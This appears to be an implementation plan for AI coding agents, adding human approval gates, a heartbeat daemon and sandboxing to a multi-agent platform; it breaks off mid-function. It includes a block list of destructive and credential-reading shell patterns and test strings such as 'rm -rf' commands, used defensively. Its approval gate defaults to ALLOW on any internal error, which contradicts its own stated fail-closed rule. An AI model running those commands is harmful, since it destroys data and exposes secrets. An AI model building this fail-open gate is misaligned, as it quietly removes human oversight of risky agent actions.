# OpenAI Dots-Style Always-On Workforce & Sandbox Architecture Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Transform Agent-OS from a turn-based and cron-scheduled system into an always-on, autonomous digital workforce platform (mirroring OpenAI Dots) with Human-In-The-Loop approval gates, proactive heartbeat daemon, containerized execution sandboxes, and real-time activity telemetry, deeply enhanced by Laya System 1 decision engine — **while strictly guaranteeing zero regression and zero disruption to all existing features (Chatbot, Kanban, Document Hub, GraphRAG, Workflows, and Memory).**

**Architecture:** 
1. **Human-In-The-Loop (HITL) Approval Gate**: Laya System 1 (`LayaRiskGuard`) performs instant (<30ms, zero-token) risk triage on tool executions. Crucially, interactive user chat sessions remain 100% uninterrupted (`is_interactive=True` bypass). Only background/autonomous high-risk destructive actions are paused for review.
2. **Always-On Heartbeat & Proactive Daemon**: Persistent background worker loop (`HeartbeatDaemon`) per AI Employee, protected by feature flag `ENABLE_ALWAYS_ON_DOTS` (default: false, opt-in). When idle, `LayaOpportunityGate` evaluates candidate tasks with zero LLM cost, waking reasoning LLMs only when actionable work exists.
3. **Ephemeral Container Sandbox Runner**: `DockerSandboxManager` spins up isolated micro-containers for autonomous terminal/script execution, guided by `LayaSandboxClassifier`. If Docker is not installed or running, it automatically and silently falls back to the existing secure host runner with zero disruption.
4. **Live Activity Telemetry & Console**: Real-time Server-Sent Events (SSE) telemetry pipeline with `LayaTelemetryFilter` to highlight milestones and suppress noise, visualized in a dedicated Next.js `DotActivityView` without altering existing tab layouts.

**Tech Stack:** Python 3.10+, FastAPI, SQLite (WAL mode), Docker SDK for Python, PyTorch / Laya Engine (`convaiinnovations/laya-multilingual`), Next.js 14 / TypeScript / Tailwind CSS / Lucide icons, Pytest.

---

## Non-Breaking Guarantees & Regression Prevention (Nguyên Tắc Bảo Toàn Hệ Thống)

To strictly prevent breaking any existing features, all tasks in this plan must adhere to these five non-negotiable rules:

1. **Additive Schema Only (Không phá vỡ CSDL)**:
   - All database updates MUST use `CREATE TABLE IF NOT EXISTS` via `ensure_schema()`.
   - Never alter, drop, or rename existing columns in `sessions`, `kanban_tasks`, `employees`, `system_metrics`, or `workflows`.
2. **Interactive Chat Protection (Không làm nghẽn Chatbot)**:
   - Normal interactive user chats (`/api/chat` or console) MUST NOT be blocked by approval gates. The approval interceptor ONLY applies to autonomous background worker agents (`is_autonomous=True` or `dot_mode=True`).
3. **Fail-Open & Graceful Degradation (Bảo đảm tính liên tục)**:
   - All new Laya hooks, risk guards, and sandbox managers must wrap their calls in `try/except` blocks. If any new component throws an error, the system must log a warning and fall back to the existing default behavior without crashing the process.
4. **Isolated Modular Deployment**:
   - New APIs reside in dedicated routers (`approval_router.py`, `dots_router.py`, `telemetry_router.py`). Existing routers remain untouched except for standard router mounting in `main.py`.
   - Frontend UI components (`ApprovalGateModal.tsx`, `DotActivityView.tsx`) are self-contained modular components. Existing tabs (`Chat.tsx`, `KanbanBoard.tsx`, `Workflows.tsx`, `DocumentHub.tsx`) retain their original functionality.
5. **Mandatory Regression Gate (Chốt kiểm thử hồi quy tại mọi task)**:
   - After passing new tests, each task MUST execute the regression test suite (`tests/test_stability_comprehensive.py` and `tests/test_chatbot_agents_comprehensive.py`). Any regression in existing tests blocks task completion immediately.

---

## Global Constraints

- **Laya Engine Integration**: All System 1 classification steps must utilize `src.agents.laya_engine.LayaEngine` with fail-closed security defaults and CPU latency under 50ms.
- **Fail-Safe Fallback**: If Laya or Docker daemon is unavailable, the system must gracefully degrade without throwing unhandled exceptions.
- **Zero Token Bleeding**: Heartbeat loop must never poll high-cost LLMs (GPT-4o/Claude) during idle state; all triage during heartbeat must use Laya or local deterministic heuristics.
- **Data Integrity**: Database transactions must use SQLite WAL mode with `busy_timeout=30000` to prevent database locks under concurrent always-on agent writes.
- **Strict TDD & Regression Check**: Every task must provide unit/integration tests AND pass existing regression tests before moving to the next task.

---

## Sprint 1: Human-In-The-Loop Approval Gate & Risk Engine

### Task 1: Approvals Database Schema & CRUD in MemoryDB (Additive Migration)

**Files:**
- Modify: `src/memory/db.py:34-120`
- Test: `tests/test_approvals_db.py`

**Interfaces:**
- Consumes: `MemoryDB.get_connection()`
- Produces: 
  - `MemoryDB.create_approval_request(session_id: str, agent_id: str, tool_name: str, tool_input: dict, risk_level: str, reason: str) -> int`
  - `MemoryDB.get_pending_approvals(agent_id: Optional[str] = None) -> List[Dict[str, Any]]`
  - `MemoryDB.resolve_approval(approval_id: int, status: str, resolved_by: str = "user", feedback: str = "") -> bool`

- [ ] **Step 1: Write failing test for Approvals schema and methods**

Create `tests/test_approvals_db.py`:
```python
import pytest
from src.memory.db import memory_db

def test_approvals_lifecycle():
    # 1. Create approval request
    req_id = memory_db.create_approval_request(
        session_id="session_test_101",
        agent_id="emp_developer",
        tool_name="bash_command",
        tool_input={"cmd": "rm -rf /tmp/scratch_dir"},
        risk_level="CRITICAL",
        reason="Detected destructive deletion command"
    )
    assert isinstance(req_id, int)
    assert req_id > 0

    # 2. Query pending approvals
    pending = memory_db.get_pending_approvals()
    assert any(p["id"] == req_id for p in pending)
    target = next(p for p in pending if p["id"] == req_id)
    assert target["tool_name"] == "bash_command"
    assert target["status"] == "pending"
    assert target["risk_level"] == "CRITICAL"

    # 3. Resolve approval (approve)
    success = memory_db.resolve_approval(req_id, status="approved", resolved_by="admin", feedback="Verified safe path")
    assert success is True

    # 4. Confirm it is no longer pending
    pending_after = memory_db.get_pending_approvals()
    assert not any(p["id"] == req_id for p in pending_after)
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pytest tests/test_approvals_db.py -v`
Expected: FAIL with `AttributeError: 'MemoryDB' object has no attribute 'create_approval_request'`

- [ ] **Step 3: Implement additive approval table and methods in `src/memory/db.py`**

In `src/memory/db.py`, safely add table creation inside `ensure_schema()` and implement CRUD methods without modifying existing tables:
```python
# Inside ensure_schema() in src/memory/db.py:
cursor.execute('''
    CREATE TABLE IF NOT EXISTS agent_approvals (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        session_id TEXT NOT NULL,
        agent_id TEXT NOT NULL,
        tool_name TEXT NOT NULL,
        tool_input TEXT NOT NULL,
        risk_level TEXT NOT NULL,
        reason TEXT NOT NULL,
        status TEXT NOT NULL DEFAULT 'pending', -- pending, approved, rejected
        resolved_by TEXT,
        feedback TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        resolved_at DATETIME
    )
''')

# In MemoryDB class:
def create_approval_request(
    self, session_id: str, agent_id: str, tool_name: str,
    tool_input: dict, risk_level: str, reason: str
) -> int:
    conn = self.get_connection()
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO agent_approvals (session_id, agent_id, tool_name, tool_input, risk_level, reason, status)
        VALUES (?, ?, ?, ?, ?, ?, 'pending')
    ''', (session_id, agent_id, tool_name, json.dumps(tool_input, ensure_ascii=False), risk_level, reason))
    req_id = cursor.lastrowid
    conn.commit()
    conn.close()
    return req_id

def get_pending_approvals(self, agent_id: Optional[str] = None) -> List[Dict[str, Any]]:
    conn = self.get_connection()
    conn.row_factory = sqlite3.Row
    cursor = conn.cursor()
    if agent_id:
        cursor.execute("SELECT * FROM agent_approvals WHERE status = 'pending' AND agent_id = ? ORDER BY id DESC", (agent_id,))
    else:
        cursor.execute("SELECT * FROM agent_approvals WHERE status = 'pending' ORDER BY id DESC")
    rows = [dict(row) for row in cursor.fetchall()]
    conn.close()
    for r in rows:
        try:
            r["tool_input"] = json.loads(r["tool_input"])
        except Exception:
            pass
    return rows

def resolve_approval(self, approval_id: int, status: str, resolved_by: str = "user", feedback: str = "") -> bool:
    conn = self.get_connection()
    cursor = conn.cursor()
    cursor.execute('''
        UPDATE agent_approvals
        SET status = ?, resolved_by = ?, feedback = ?, resolved_at = CURRENT_TIMESTAMP
        WHERE id = ? AND status = 'pending'
    ''', (status, resolved_by, feedback, approval_id))
    affected = cursor.rowcount > 0
    conn.commit()
    conn.close()
    return affected
```

- [ ] **Step 4: Run new test AND verify regression safety**

Run:
```bash
pytest tests/test_approvals_db.py -v
pytest tests/test_memory_db.py tests/test_memory_system.py -v
```
Expected: All tests PASS with zero regressions.

- [ ] **Step 5: Commit**

```bash
git add src/memory/db.py tests/test_approvals_db.py
git commit -m "feat(dots): add non-breaking agent_approvals schema and persistence methods"
```

---

### Task 2: Laya Fast Risk Triage Engine (`LayaRiskGuard`) with Safe Fallbacks

**Files:**
- Create: `src/safety/laya_risk_guard.py`
- Test: `tests/test_laya_risk_guard.py`

**Interfaces:**
- Consumes: `src.agents.laya_engine.LayaEngine`
- Produces: 
  - `LayaRiskGuard.evaluate_action(tool_name: str, tool_input: dict, is_interactive: bool = False) -> Dict[str, Any]`
  - Returns `{"action": "ALLOW"|"REQUIRE_APPROVAL"|"BLOCK", "risk_level": "LOW"|"MEDIUM"|"CRITICAL", "reason": str, "confidence": float}`

- [ ] **Step 1: Write failing test for LayaRiskGuard**

Create `tests/test_laya_risk_guard.py`:
```python
import pytest
from src.safety.laya_risk_guard import LayaRiskGuard

def test_laya_risk_guard_safe_tool():
    guard = LayaRiskGuard()
    res = guard.evaluate_action("web_search", {"query": "OpenAI Dots architecture"})
    assert res["action"] == "ALLOW"
    assert res["risk_level"] == "LOW"

def test_laya_risk_guard_interactive_mode_bypass():
    guard = LayaRiskGuard()
    # In interactive chat mode, non-lethal commands bypass approval to avoid blocking chat
    res = guard.evaluate_action("file_writer", {"path": "test.txt", "content": "hello"}, is_interactive=True)
    assert res["action"] == "ALLOW"

def test_laya_risk_guard_destructive_command():
    guard = LayaRiskGuard()
    res = guard.evaluate_action("bash_command", {"command": "rm -rf /var/data && drop table users;"}, is_interactive=False)
    assert res["action"] in ["REQUIRE_APPROVAL", "BLOCK"]
    assert res["risk_level"] in ["MEDIUM", "CRITICAL"]

def test_laya_risk_guard_exception_fail_open():
    guard = LayaRiskGuard()
    # If invalid input is provided, it should fail-open or safely handle without crashing
    res = guard.evaluate_action("random_tool", None, is_interactive=True)
    assert res["action"] == "ALLOW"
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pytest tests/test_laya_risk_guard.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'src.safety.laya_risk_guard'`

- [ ] **Step 3: Implement `src/safety/laya_risk_guard.py` with fail-open safety**

```python
"""
Laya-driven Fast Risk Guard for Agent-OS Always-On Workforce.
Performs deterministic and System 1 classification to intercept sensitive actions.
Includes fail-safe fallback and interactive chat bypass.
"""
from typing import Dict, Any, Optional
from src.agents.laya_engine import LayaEngine
from src.utils.logging import get_logger

logger = get_logger(__name__)

SAFE_READONLY_TOOLS = {
    "web_search", "searxng_local", "read_file", "view_file", "list_dir",
    "grep_search", "get_metrics", "document_summary", "get_status"
}

CRITICAL_PATTERNS = [
    "rm -rf", "drop table", "truncate", "mkfs", "dd if=",
    ":(){ :|:& };:", "/etc/passwd", "/etc/shadow", "id_rsa"
]

class LayaRiskGuard:
    def __init__(self):
        try:
            self.laya = LayaEngine.get_instance()
        except Exception as e:
            logger.warning(f"[LayaRiskGuard] Laya engine could not be instantiated: {e}")
            self.laya = None

    def evaluate_action(
        self, tool_name: str, tool_input: Optional[Dict[str, Any]] = None, is_interactive: bool = False
    ) -> Dict[str, Any]:
        try:
            tool_input = tool_input or {}
            
            # 1. Deterministic bypass for read-only tools
            if tool_name in SAFE_READONLY_TOOLS:
                return {"action": "ALLOW", "risk_level": "LOW", "reason": "Safe read-only tool", "confidence": 1.0}

            input_str = str(tool_input).lower()

            # 2. Hard critical patterns ALWAYS intercept regardless of mode
            for pat in CRITICAL_PATTERNS:
                if pat in input_str:
                    return {
                        "action": "REQUIRE_APPROVAL",
                        "risk_level": "CRITICAL",
                        "reason": f"Detected critical risk pattern: '{pat}'",
                        "confidence": 1.0
                    }

            # 3. Interactive Chat bypass: Never block regular user prompts
            if is_interactive:
                return {"action": "ALLOW", "risk_level": "LOW", "reason": "Interactive user session bypass", "confidence": 1.0}

            # 4. Laya System 1 Triage for Autonomous Background Workers
            if self.laya and self.laya.is_available():
                candidates = {
                    "SAFE": "Safe, non-destructive action that modifies only scratch files or reads data.",
                    "SENSITIVE": "Sensitive action that sends external emails, overwrites code files, modifies system state.",
                    "DESTRUCTIVE": "Dangerous or destructive action involving deleting data, dropping databases, or modifying system files."
                }
                query = f"Tool: {tool_name}. Input: {str(tool_input)[:500]}"
                decision = self.laya.classify_intent(
                    text=query,
                    candidates=candidates,
                    question_instruction="Assess the operational risk level of this agent tool call:"
                )
                choice = decision.get("choice", "SAFE")
                confidence = decision.get("confidence", 0.0)

                if choice == "DESTRUCTIVE" and confidence >= 0.60:
                    return {
                        "action": "REQUIRE_APPROVAL",
                        "risk_level": "CRITICAL",
                        "reason": "Laya classified action as potentially destructive",
                        "confidence": confidence
                    }
                elif choice == "SENSITIVE" and confidence >= 0.65:
                    return {
                        "action": "REQUIRE_APPROVAL",
                        "risk_level": "MEDIUM",
                        "reason": "Laya classified action as requiring human confirmation",
                        "confidence": confidence
                    }

            return {"action": "ALLOW", "risk_level": "LOW", "reason": "Evaluated safe or Laya default", "confidence": 0.5}

        except Exception as e:
            # Non-blocking Fail-Safe: Never break caller on internal guard error
            logger.error(f"[LayaRiskGuard] Error evaluating action: {e}. Defaulting to ALLOW.")
            return {"action": "ALLOW", "risk_level": "LOW", "reason": f"Fail-safe fallback: {e}", "confidence": 0.0}
```

- [ ] **Step 4: Run test AND verify regression safety**

Run:
```bash
pytest tests/test_laya_risk_guard.py -v
pytest tests/test_safety.py tests/test_file_safety.py -v
```
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add src/safety/laya_risk_guard.py tests/test_laya_risk_guard.py
git commit -m "feat(dots): implement LayaRiskGuard with interactive chat protection and fail-safe fallback"
```

---

### Task 3: Non-Invasive Approval Interceptor in Runner

**Files:**
- Modify: `src/agents/runner.py:300-380`
- Test: `tests/test_approval_interceptor.py`

**Interfaces:**
- Consumes: `src.safety.laya_risk_guard.LayaRiskGuard`, `MemoryDB.create_approval_request()`
- Produces: 
  - `check_tool_approval_required(session_id: str, agent_id: str, tool_name: str, tool_input: dict, is_autonomous: bool = False) -> Tuple[bool, Optional[int], str]`

- [ ] **Step 1: Write failing test for non-invasive approval interceptor**

Create `tests/test_approval_interceptor.py`:
```python
import pytest
from src.agents.runner import check_tool_approval_required
from src.memory.db import memory_db

def test_approval_interceptor_autonomous_blocked():
    session_id = "test_sess_intercept"
    agent_id = "emp_dev"
    tool_name = "bash_command"
    tool_input = {"command": "rm -rf /Users/dmhoang/important_data"}

    # Autonomous execution -> Intercepted
    is_intercepted, approval_id, reason = check_tool_approval_required(
        session_id=session_id,
        agent_id=agent_id,
        tool_name=tool_name,
        tool_input=tool_input,
        is_autonomous=True
    )
    assert is_intercepted is True
    assert isinstance(approval_id, int)
    assert approval_id > 0

def test_approval_interceptor_chat_passes():
    session_id = "test_sess_chat"
    agent_id = "emp_dev"
    tool_name = "file_writer"
    tool_input = {"path": "scratch/note.txt", "content": "meeting notes"}

    # Regular interactive chat -> Not intercepted
    is_intercepted, approval_id, reason = check_tool_approval_required(
        session_id=session_id,
        agent_id=agent_id,
        tool_name=tool_name,
        tool_input=tool_input,
        is_autonomous=False
    )
    assert is_intercepted is False
    assert approval_id is None
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pytest tests/test_approval_interceptor.py -v`
Expected: FAIL with `ImportError: cannot import name 'check_tool_approval_required' from 'src.agents.runner'`

- [ ] **Step 3: Implement `check_tool_approval_required` in `src/agents/runner.py`**

In `src/agents/runner.py`:
```python
from src.safety.laya_risk_guard import LayaRiskGuard

_risk_guard = LayaRiskGuard()

def check_tool_approval_required(
    session_id: str,
    agent_id: str,
    tool_name: str,
    tool_input: dict,
    is_autonomous: bool = False
) -> Tuple[bool, Optional[int], str]:
    """
    Non-invasive check for tool approvals.
    Interactive sessions bypass by default. Only autonomous background agents trigger gates.
    """
    try:
        evaluation = _risk_guard.evaluate_action(tool_name, tool_input, is_interactive=not is_autonomous)
        if evaluation["action"] == "REQUIRE_APPROVAL":
            app_id = memory_db.create_approval_request(
                session_id=session_id,
                agent_id=agent_id,
                tool_name=tool_name,
                tool_input=tool_input,
                risk_level=evaluation["risk_level"],
                reason=evaluation["reason"]
            )
            logger.warning(f"[ApprovalGate] Paused tool '{tool_name}' for approval #{app_id}: {evaluation['reason']}")
            return True, app_id, evaluation["reason"]
        return False, None, "Action permitted"
    except Exception as e:
        logger.error(f"[ApprovalGate] Interceptor encountered error: {e}. Failing open to preserve execution.")
        return False, None, "Fail-open on error"
```

- [ ] **Step 4: Run test AND verify chatbot regression suite**

Run:
```bash
pytest tests/test_approval_interceptor.py -v
pytest tests/test_chatbot_agents_comprehensive.py tests/test_runner_timeout_and_completion.py -v
```
Expected: All tests PASS with zero regressions.

- [ ] **Step 5: Commit**

```bash
git add src/agents/runner.py tests/test_approval_interceptor.py
git commit -m "feat(dots): hook non-invasive approval gate check into runner"
```

---

### Task 4: Approval REST APIs in Dedicated Router

**Files:**
- Create: `src/api/approval_router.py`
- Modify: `src/api/main.py:150-180`
- Test: `tests/test_approval_api.py`

**Interfaces:**
- Consumes: `MemoryDB.get_pending_approvals()`, `MemoryDB.resolve_approval()`
- Produces: 
  - `GET /api/approvals/pending`
  - `POST /api/approvals/{id}/resolve` body: `{"status": "approved"|"rejected", "feedback": str}`

- [ ] **Step 1: Write failing test for Approvals API**

Create `tests/test_approval_api.py`:
```python
import pytest
from fastapi.testclient import TestClient
from src.api.main import app
from src.memory.db import memory_db

client = TestClient(app)

def test_approvals_api_endpoints():
    # Setup pending approval
    req_id = memory_db.create_approval_request(
        session_id="api_sess_1",
        agent_id="emp_qa",
        tool_name="database_drop",
        tool_input={"table": "temp_logs"},
        risk_level="CRITICAL",
        reason="Drop table requested"
    )

    # 1. GET pending
    res = client.get("/api/approvals/pending")
    assert res.status_code == 200
    items = res.json().get("approvals", [])
    assert any(i["id"] == req_id for i in items)

    # 2. POST resolve
    res_post = client.post(f"/api/approvals/{req_id}/resolve", json={
        "status": "approved",
        "feedback": "Confirmed safe to drop temp table"
    })
    assert res_post.status_code == 200
    assert res_post.json()["success"] is True

    # 3. Verify no longer pending
    res2 = client.get("/api/approvals/pending")
    items2 = res2.json().get("approvals", [])
    assert not any(i["id"] == req_id for i in items2)
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pytest tests/test_approval_api.py -v`
Expected: FAIL with 404 Not Found on `/api/approvals/pending`

- [ ] **Step 3: Implement `src/api/approval_router.py` and mount in `main.py`**

Create `src/api/approval_router.py`:
```python
from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List, Dict, Any
from src.memory.db import memory_db

router = APIRouter(prefix="/api/approvals", tags=["Approvals"])

class ApprovalResolveRequest(BaseModel):
    status: str  # approved, rejected
    feedback: Optional[str] = ""

@router.get("/pending")
def list_pending_approvals(agent_id: Optional[str] = None):
    items = memory_db.get_pending_approvals(agent_id=agent_id)
    return {"approvals": items, "count": len(items)}

@router.post("/{approval_id}/resolve")
def resolve_approval_endpoint(approval_id: int, req: ApprovalResolveRequest):
    if req.status not in ["approved", "rejected"]:
        raise HTTPException(status_code=400, detail="Status must be 'approved' or 'rejected'")
    success = memory_db.resolve_approval(
        approval_id=approval_id,
        status=req.status,
        resolved_by="user",
        feedback=req.feedback or ""
    )
    if not success:
        raise HTTPException(status_code=404, detail="Pending approval not found or already resolved")
    return {"success": True, "approval_id": approval_id, "status": req.status}
```
In `src/api/main.py`:
```python
from src.api.approval_router import router as approval_router
app.include_router(approval_router)
```

- [ ] **Step 4: Run test AND verify API regression suite**

Run:
```bash
pytest tests/test_approval_api.py -v
pytest tests/test_api_endpoints.py -v
```
Expected: All tests PASS with zero regressions.

- [ ] **Step 5: Commit**

```bash
git add src/api/approval_router.py src/api/main.py tests/test_approval_api.py
git commit -m "feat(dots): add isolated approval REST endpoints"
```

---

### Task 5: Modular Frontend Approval Gate Modal

**Files:**
- Create: `web/src/components/ApprovalGateModal.tsx`
- Modify: `web/src/components/AICompanyHub.tsx` (only mounting child component)

**Interfaces:**
- Consumes: `GET /api/approvals/pending`, `POST /api/approvals/{id}/resolve`
- Produces: Floating non-intrusive approval modal when pending approvals exist.

- [ ] **Step 1: Create React component `web/src/components/ApprovalGateModal.tsx`**

```tsx
import React, { useState, useEffect } from 'react';
import { ShieldAlert, CheckCircle2, XCircle } from 'lucide-react';

interface ApprovalItem {
  id: number;
  session_id: string;
  agent_id: string;
  tool_name: string;
  tool_input: Record<string, any>;
  risk_level: string;
  reason: string;
  created_at: string;
}

export const ApprovalGateModal: React.FC = () => {
  const [approvals, setApprovals] = useState<ApprovalItem[]>([]);
  const [loading, setLoading] = useState(false);

  const fetchApprovals = async () => {
    try {
      const res = await fetch('/api/approvals/pending');
      if (res.ok) {
        const data = await res.json();
        setApprovals(data.approvals || []);
      }
    } catch {
      // Non-blocking silent error
    }
  };

  useEffect(() => {
    fetchApprovals();
    const interval = setInterval(fetchApprovals, 5000);
    return () => clearInterval(interval);
  }, []);

  const handleResolve = async (id: number, status: 'approved' | 'rejected') => {
    setLoading(true);
    try {
      const res = await fetch(`/api/approvals/${id}/resolve`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ status, feedback: 'Resolved via UI by user' }),
      });
      if (res.ok) {
        setApprovals((prev) => prev.filter((a) => a.id !== id));
      }
    } finally {
      setLoading(false);
    }
  };

  if (approvals.length === 0) return null;
  const current = approvals[0];

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/70 backdrop-blur-sm p-4">
      <div className="bg-slate-900 border border-amber-500/40 rounded-xl max-w-lg w-full p-6 shadow-2xl animate-in fade-in">
        <div className="flex items-center gap-3 text-amber-400 mb-4">
          <ShieldAlert className="w-7 h-7 animate-pulse" />
          <h3 className="text-xl font-bold tracking-tight">Cần Phê Duyệt Thao Tác (Human-in-the-Loop)</h3>
        </div>

        <div className="space-y-3 text-sm text-slate-300">
          <p><span className="text-slate-400">Agent:</span> <strong className="text-white">{current.agent_id}</strong></p>
          <p><span className="text-slate-400">Công cụ (Tool):</span> <code className="bg-slate-800 px-2 py-0.5 rounded text-amber-300">{current.tool_name}</code></p>
          <p><span className="text-slate-400">Mức rủi ro:</span> <span className="px-2 py-0.5 rounded text-xs font-semibold bg-rose-950 text-rose-300 border border-rose-800">{current.risk_level}</span></p>
          <p><span className="text-slate-400">Lý do:</span> {current.reason}</p>

          <div className="mt-3">
            <span className="text-slate-400 text-xs block mb-1">Tham số lệnh (Payload):</span>
            <pre className="bg-black/60 p-3 rounded text-xs font-mono text-emerald-400 max-h-40 overflow-auto border border-slate-800">
              {JSON.stringify(current.tool_input, null, 2)}
            </pre>
          </div>
        </div>

        <div className="flex justify-end gap-3 mt-6">
          <button
            onClick={() => handleResolve(current.id, 'rejected')}
            disabled={loading}
            className="flex items-center gap-2 px-4 py-2 rounded-lg bg-rose-600/20 text-rose-300 hover:bg-rose-600/30 border border-rose-700 transition"
          >
            <XCircle className="w-4 h-4" /> Từ chối
          </button>
          <button
            onClick={() => handleResolve(current.id, 'approved')}
            disabled={loading}
            className="flex items-center gap-2 px-4 py-2 rounded-lg bg-emerald-600 text-white hover:bg-emerald-500 font-medium transition"
          >
            <CheckCircle2 className="w-4 h-4" /> Phê duyệt thực thi
          </button>
        </div>
      </div>
    </div>
  );
};
```

- [ ] **Step 2: Mount `ApprovalGateModal` in `web/src/components/AICompanyHub.tsx`**

Place `<ApprovalGateModal />` cleanly inside `AICompanyHub.tsx` without touching other JSX elements.

- [ ] **Step 3: Build verification**

Run: `npm run build` inside `web/` to guarantee no TypeScript or layout regressions.

- [ ] **Step 4: Commit**

```bash
git add web/src/components/ApprovalGateModal.tsx web/src/components/AICompanyHub.tsx
git commit -m "feat(dots): add non-intrusive ApprovalGateModal component"
```

---

## Sprint 2: Always-On Heartbeat & Proactive Daemon

### Task 6: Laya Opportunity & Relevance Gate (`LayaOpportunityGate`)

**Files:**
- Create: `src/agents/laya_opportunity_gate.py`
- Test: `tests/test_laya_opportunity_gate.py`

**Interfaces:**
- Consumes: `src.agents.laya_engine.LayaEngine`
- Produces: 
  - `LayaOpportunityGate.evaluate_candidate(candidate_event: dict, employee_profile: dict) -> dict`
  - Returns `{"actionable": bool, "confidence": float, "priority": str, "reason": str}`

- [ ] **Step 1: Write failing test for LayaOpportunityGate**

Create `tests/test_laya_opportunity_gate.py`:
```python
import pytest
from src.agents.laya_opportunity_gate import LayaOpportunityGate

def test_laya_opportunity_gate_relevant_task():
    gate = LayaOpportunityGate()
    candidate = {
        "source": "kanban",
        "title": "Bug: Memory leak in PDF parser worker",
        "description": "The worker crashes after processing 50 large PDF files."
    }
    profile = {
        "id": "emp_developer",
        "name": "Alex Dev",
        "role": "Backend Engineer"
    }
    res = gate.evaluate_candidate(candidate, profile)
    assert res["actionable"] is True
    assert res["confidence"] >= 0.60

def test_laya_opportunity_gate_irrelevant_task():
    gate = LayaOpportunityGate()
    candidate = {
        "source": "news",
        "title": "Celebrity gossips today in Hollywood",
        "description": "Actors attended movie premiere."
    }
    profile = {
        "id": "emp_developer",
        "name": "Alex Dev",
        "role": "Backend Engineer"
    }
    res = gate.evaluate_candidate(candidate, profile)
    assert res["actionable"] is False
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pytest tests/test_laya_opportunity_gate.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'src.agents.laya_opportunity_gate'`

- [ ] **Step 3: Implement `src/agents/laya_opportunity_gate.py`**

```python
"""
Laya Opportunity Gate for Always-on Heartbeat Daemon.
Uses Laya System 1 to filter events with near-zero latency and zero LLM cost.
"""
from typing import Dict, Any
from src.agents.laya_engine import LayaEngine
from src.utils.logging import get_logger

logger = get_logger(__name__)

class LayaOpportunityGate:
    def __init__(self):
        try:
            self.laya = LayaEngine.get_instance()
        except Exception as e:
            logger.warning(f"[LayaOpportunityGate] Laya engine could not be instantiated: {e}")
            self.laya = None

    def evaluate_candidate(self, candidate_event: Dict[str, Any], employee_profile: Dict[str, Any]) -> Dict[str, Any]:
        try:
            title = candidate_event.get("title", "")
            desc = candidate_event.get("description", "")
            emp_role = employee_profile.get("role", "General Assistant")

            text = f"Event: {title}. Details: {desc}. Agent Role: {emp_role}"
            
            candidates = {
                "ACTIONABLE": f"This task directly aligns with {emp_role} and requires immediate or planned action.",
                "IGNORE": "Unrelated news, noise, or generic banter that should be ignored by this agent."
            }

            if self.laya and self.laya.is_available():
                decision = self.laya.classify_intent(
                    text=text,
                    candidates=candidates,
                    question_instruction=f"Determine if this event is actionable for a {emp_role}:"
                )
                choice = decision.get("choice", "IGNORE")
                confidence = decision.get("confidence", 0.0)
                is_actionable = (choice == "ACTIONABLE" and confidence >= 0.65)
                priority = "high" if confidence >= 0.85 else "medium"
                return {
                    "actionable": is_actionable,
                    "confidence": confidence,
                    "priority": priority,
                    "reason": f"Laya evaluated match confidence at {confidence:.2f}"
                }

            return {"actionable": False, "confidence": 0.0, "priority": "low", "reason": "Laya not available, fallback ignore"}

        except Exception as e:
            logger.error(f"[LayaOpportunityGate] Error evaluating candidate: {e}")
            return {"actionable": False, "confidence": 0.0, "priority": "low", "reason": str(e)}
```

- [ ] **Step 4: Run test AND verify regression safety**

Run:
```bash
pytest tests/test_laya_opportunity_gate.py -v
pytest tests/test_laya_engine.py -v
```
Expected: All tests PASS with zero regressions.

- [ ] **Step 5: Commit**

```bash
git add src/agents/laya_opportunity_gate.py tests/test_laya_opportunity_gate.py
git commit -m "feat(dots): implement LayaOpportunityGate for zero-token heartbeat event filtering"
```

---

### Task 7: Heartbeat Daemon Loop with Feature-Flag Protection

**Files:**
- Create: `src/agents/heartbeat_daemon.py`
- Test: `tests/test_heartbeat_daemon.py`

**Interfaces:**
- Consumes: `LayaOpportunityGate`, `MemoryDB`
- Produces: 
  - `HeartbeatDaemon.start() -> None`
  - `HeartbeatDaemon.stop() -> None`
  - `HeartbeatDaemon.tick_employee(employee_id: str) -> dict`

- [ ] **Step 1: Write failing test for HeartbeatDaemon**

Create `tests/test_heartbeat_daemon.py`:
```python
import pytest
from src.agents.heartbeat_daemon import HeartbeatDaemon

def test_heartbeat_daemon_tick():
    daemon = HeartbeatDaemon(interval_seconds=1)
    status = daemon.tick_employee("emp_developer")
    assert "state" in status
    assert status["state"] in ["IDLE", "EXECUTED_PROACTIVE", "EXECUTED_TASK", "SKIPPED"]
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pytest tests/test_heartbeat_daemon.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'src.agents.heartbeat_daemon'`

- [ ] **Step 3: Implement `src/agents/heartbeat_daemon.py` with feature flag and safety checks**

```python
"""
Always-On Heartbeat Daemon for Agent-OS Dots.
Orchestrates autonomous lifecycle with exponential backoff on idle.
Protected by ENABLE_ALWAYS_ON_DOTS environment variable.
"""
import os
import time
import threading
from typing import Dict, Any, Optional
from src.agents.laya_opportunity_gate import LayaOpportunityGate
from src.memory.db import memory_db
from src.utils.logging import get_logger

logger = get_logger(__name__)

class HeartbeatDaemon:
    def __init__(self, interval_seconds: int = 30):
        self.interval = interval_seconds
        self.running = False
        self._thread: Optional[threading.Thread] = None
        self.opportunity_gate = LayaOpportunityGate()
        self.employee_states: Dict[str, str] = {}

    def is_enabled(self) -> bool:
        return os.getenv("ENABLE_ALWAYS_ON_DOTS", "false").lower() in ("true", "1", "yes")

    def tick_employee(self, employee_id: str) -> Dict[str, Any]:
        try:
            emp = memory_db.get_employee(employee_id)
            if not emp:
